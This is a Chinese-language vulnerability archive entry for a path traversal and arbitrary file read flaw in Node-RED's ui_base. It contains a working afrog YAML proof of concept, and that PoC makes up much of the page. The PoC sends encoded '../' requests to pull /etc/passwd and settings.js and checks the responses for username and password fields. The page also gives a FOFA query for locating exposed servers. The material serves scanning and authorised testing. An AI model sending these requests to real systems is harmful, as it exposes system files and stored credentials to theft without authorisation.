---
title: 'node-red-ui-base-anyfile-read: Node-RED ui_base 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Node-RED ui_base
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/node-red-ui-base-anyfile-read.yaml
biupoc_url: https://poc.biu.life/ti/CPUoMcqbHA7pApE7V14y8uUFnCoCRztJY2QKe0XM_r12MJd2XV_vJCFQ8Pi0nrDREH47RytmX9wzgAosmi5TFT6uWpdh-W0XkbxgNFevRLPYe4W7kkdJHLSy_No
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Node-RED-ui_base-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://a1andns.github.io/post/Node-RED%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9ECVE-2021-3223
- https://avd.aliyun.com/detail?id=AVD-2021-3223
- https://security.snyk.io/vuln/SNYK-JS-NODEREDDASHBOARD-1065260
- https://pentest-tools.com/vulnerabilities-exploits/node-red-local-file-inclusion_141
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Node-RED/Node-RED%20ui_base%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
- https://www.ddpoc.com/DVB-2021-2554.html
- https://sploitus.com/exploit?id=SSV:99283
---

# node-red-ui-base-anyfile-read: Node-RED ui_base 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CPUoMcqbHA7pApE7V14y8uUFnCoCRztJY2QKe0XM_r12MJd2XV_vJCFQ8Pi0nrDREH47RytmX9wzgAosmi5TFT6uWpdh-W0XkbxgNFevRLPYe4W7kkdJHLSy_No) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Node-RED ui_base
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Node-RED 在/nodes/ui_base.js中，URL与'/ui_base/js/*'匹配，然后传递给path.join，缺乏对最终路径的验证会导致路径遍历漏洞，可以利用这个漏洞读取服务器上的敏感数据，比如settings.jsfofa: title="Node-RED"

## PoC

```yaml
id: node-red-ui-base-anyfile-read

info:
  name: Node-RED ui_base 任意文件读取漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    Node-RED 在/nodes/ui_base.js中，URL与'/ui_base/js/*'匹配，然后传递给path.join，缺乏对最终路径的验证会导致路径遍历漏洞，可以利用这个漏洞读取服务器上的敏感数据，比如settings.js
    fofa: title="Node-RED"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Node-RED%20ui_base%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: node-red,fileread
  created: 2023/09/05

rules:
  r0:
    request:
      method: GET
      path: /ui_base/js/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /ui_base/js/..%2f..%2f..%2f..%2fsettings.js
    expression: response.status == 200 && response.body.bcontains(b'username:') && response.body.bcontains(b'password:')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_node-red-ui-base-anyfile-read-node-red-ui-base-任意文件读取漏洞.yaml`](../../pocs/2025/2025_node-red-ui-base-anyfile-read-node-red-ui-base-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/node-red-ui-base-anyfile-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Node-RED-ui_base-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://a1andns.github.io/post/Node-RED%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9ECVE-2021-3223
- https://avd.aliyun.com/detail?id=AVD-2021-3223
- https://security.snyk.io/vuln/SNYK-JS-NODEREDDASHBOARD-1065260
- https://pentest-tools.com/vulnerabilities-exploits/node-red-local-file-inclusion_141
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Node-RED/Node-RED%20ui_base%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
- https://www.ddpoc.com/DVB-2021-2554.html
- https://sploitus.com/exploit?id=SSV:99283
